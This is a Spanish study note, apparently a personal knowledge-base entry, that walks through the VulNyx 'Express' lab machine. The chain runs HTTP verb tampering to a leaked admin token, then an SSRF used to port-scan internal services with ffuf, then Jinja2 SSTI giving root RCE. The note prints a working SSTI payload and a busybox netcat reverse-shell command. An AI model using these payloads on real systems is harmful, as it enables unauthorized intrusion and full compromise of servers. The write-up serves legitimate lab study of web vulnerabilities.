---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx Express
  - Express
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnyx-express

## De qué va

Máquina **Express** de VulNyx (Linux, Media, CBBH). Cadena **web → root** de APIs: un JS filtra endpoints, un **HTTP Verb Tampering** da el token admin, un **SSRF** descubre un servicio interno, y el RCE es **SSTI (Jinja2)**.

## Cadena en una línea

`api.js` lista endpoints → `/api/users?key=` bloqueado en **GET** → **HTTP Verb Tampering** (POST pasa) filtra usuarios + tokens → token admin de `JESSS` → `/api/admin/availability` (param `url`) es **SSRF** → `ffuf` escanea puertos internos → **9000** interno con param `name` → **SSTI Jinja2** → RCE root → `busybox` reverse shell.

## Foothold — verb tampering → SSRF → SSTI

> **Técnica:** [[MOC - SSRF]] · [[HTTP Verb Tampering - bypass de autorización]] · [[SSRF - matriz de referencia]] · [[MOC - SSTI]] · [[SSTI - matriz de referencia]]
>
> 1. **DevTools → Network** revela `api.js` con endpoints. `/api/users?key=` responde `wrong key` en **GET**; cambio el método a **POST** → **verb tampering** filtra usuarios + tokens; `JESSS` es admin → token `4493-3179-0912-0597`.
> 2. `/api/admin/availability` (JSON con `url`, `token`) comprueba URLs → **SSRF**. Con `ffuf` fuzzeo `http://127.0.0.1:FUZZ` → puertos **5000** (las APIs) y **9000** (interno).
> 3. El 9000 tiene `/username?name=`. `{{7*7}}` → 49; `{{7*'7'}}` → 49 no, `7777777` → **Jinja2**. RCE:
>    ```
>    {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
>    ```
> 4. **Confirma:** corre como **root**; `busybox nc <ip> 4444 -e bash` → shell root.

^foothold

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[HTTP Verb Tampering - bypass de autorización]] · [[SSRF - matriz de referencia]] · [[SSTI - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-express`)
- [ ] Candidato a zettel: **HTTP Verb Tampering** — una restricción aplicada solo a un método (GET) se evade cambiando el verbo (POST). Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[SSRF - matriz de referencia]]`): **SSRF para port-scan interno con `ffuf`** (`http://127.0.0.1:FUZZ`, filtrar por `-fw`).

## Notas

Box de APIs (CBBH) con tres bisagras encadenadas: **verb tampering** (restricción solo en GET) → **SSRF** (el param `url` llega a servicios internos) → **SSTI** (el 9000 interno es Jinja2). El SSRF acá es *acceso*, no impacto: su utilidad es alcanzar el 9000 que de otro modo no verías, igual que [[@htb-sau]].
